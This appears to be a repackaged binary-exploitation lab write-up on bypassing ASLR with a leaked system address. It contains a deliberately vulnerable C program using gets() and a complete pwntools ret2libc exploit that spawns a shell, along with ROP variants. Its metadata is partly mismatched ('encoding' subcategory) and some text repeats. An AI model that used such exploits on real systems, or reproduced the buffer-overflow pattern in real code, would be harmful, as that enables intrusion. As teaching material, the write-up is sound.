# ASLR Bypass with Given Leak

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F4E445FECB22F9AB`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/aslr/aslr-bypass-with-given-leak.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/aslr/aslr-bypass-with-given-leak.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

{% file src="../../../.gitbook/assets/aslr.zip" caption="ASLR - 32-bit" %} Just as we did for PIE, except this time we print the address of system.

## Concept

Yup, does what we expected. {% hint style="info" %} Your address of system might end in different characters - you just have a different libc version {% endhint %}

## Objective

Reproduce the documented solution for ASLR Bypass with Given Leak and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Source
- Analysis
- Exploitation
- Exploitation (command 2)

## Tools

python, pwntools, file

## Phases

### exploitation: The Source

{% file src="../../../.gitbook/assets/aslr.zip" caption="ASLR - 32-bit" %} Just as we did for PIE, except this time we print the address of system.

```c
#include 
#include 

void vuln() {
    char buffer[20];

    printf("System is at: %lp\n", system);

    gets(buffer);
}

int main() {
    vuln();

    return 0;
}

void win() {
    puts("PIE bypassed! Great job :D");
}
```

### analysis: Analysis

Yup, does what we expected. {% hint style="info" %} Your address of system might end in different characters - you just have a different libc version {% endhint %}

**Expected:** $ ./vuln-32 
System is at: 0xf7de5f00

### exploitation: Exploitation

Much of this is as we did with PIE. Note that we include the libc here - this is just another ELF object that makes our lives easier. Parse the address of system and calculate libc base from that \(as we did with PIE\): Now we can finally ret2libc, using the libc ELF object to really simplify it for us:

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
libc = elf.libc
p = process()
```

### exploitation: Exploitation (command 2)

Much of this is as we did with PIE. Note that we include the libc here - this is just another ELF object that makes our lives easier. Parse the address of system and calculate libc base from that \(as we did with PIE\): Now we can finally ret2libc, using the libc ELF object to really simplify it for us:

```python
p.recvuntil('at: ')
system_leak = int(p.recvline(), 16)

libc.address = system_leak - libc.sym['system']
log.success(f'LIBC base: {hex(libc.address)}')
```

### exploitation: Exploitation (command 3)

Much of this is as we did with PIE. Note that we include the libc here - this is just another ELF object that makes our lives easier. Parse the address of system and calculate libc base from that \(as we did with PIE\): Now we can finally ret2libc, using the libc ELF object to really simplify it for us:

```python
payload = flat(
    'A' * 32,
    libc.sym['system'],
    0x0,        # return address
    next(libc.search(b'/bin/sh'))
)

p.sendline(payload)

p.interactive()
```

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
libc = elf.libc
p = process()

p.recvuntil('at: ')
system_leak = int(p.recvline(), 16)

libc.address = system_leak - libc.sym['system']
log.success(f'LIBC base: {hex(libc.address)}')

payload = flat(
    'A' * 32,
    libc.sym['system'],
    0x0,        # return address
    next(libc.search(b'/bin/sh'))
)

p.sendline(payload)

p.interactive()
```

### analysis: Using pwntools

If you prefer, you could have changed the following payload to be more pwntoolsy: Instead, you could do: The benefit of this is it's \(arguably\) more readable, but also makes it much easier to reuse in 64-bit exploits as all the parameters are automatically resolved for you.

```python
payload = flat(
    'A' * 32,
    libc.sym['system'],
    0x0,        # return address
    next(libc.search(b'/bin/sh'))
)

p.sendline(payload)
```

### analysis: Using pwntools (command 2)

If you prefer, you could have changed the following payload to be more pwntoolsy: Instead, you could do: The benefit of this is it's \(arguably\) more readable, but also makes it much easier to reuse in 64-bit exploits as all the parameters are automatically resolved for you.

```python
binsh = next(libc.search(b'/bin/sh'))

rop = ROP(libc)
rop.raw('A' * 32)
rop.system(binsh)

p.sendline(rop.chain())
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/aslr/aslr-bypass-with-given-leak.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/aslr/aslr-bypass-with-given-leak.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
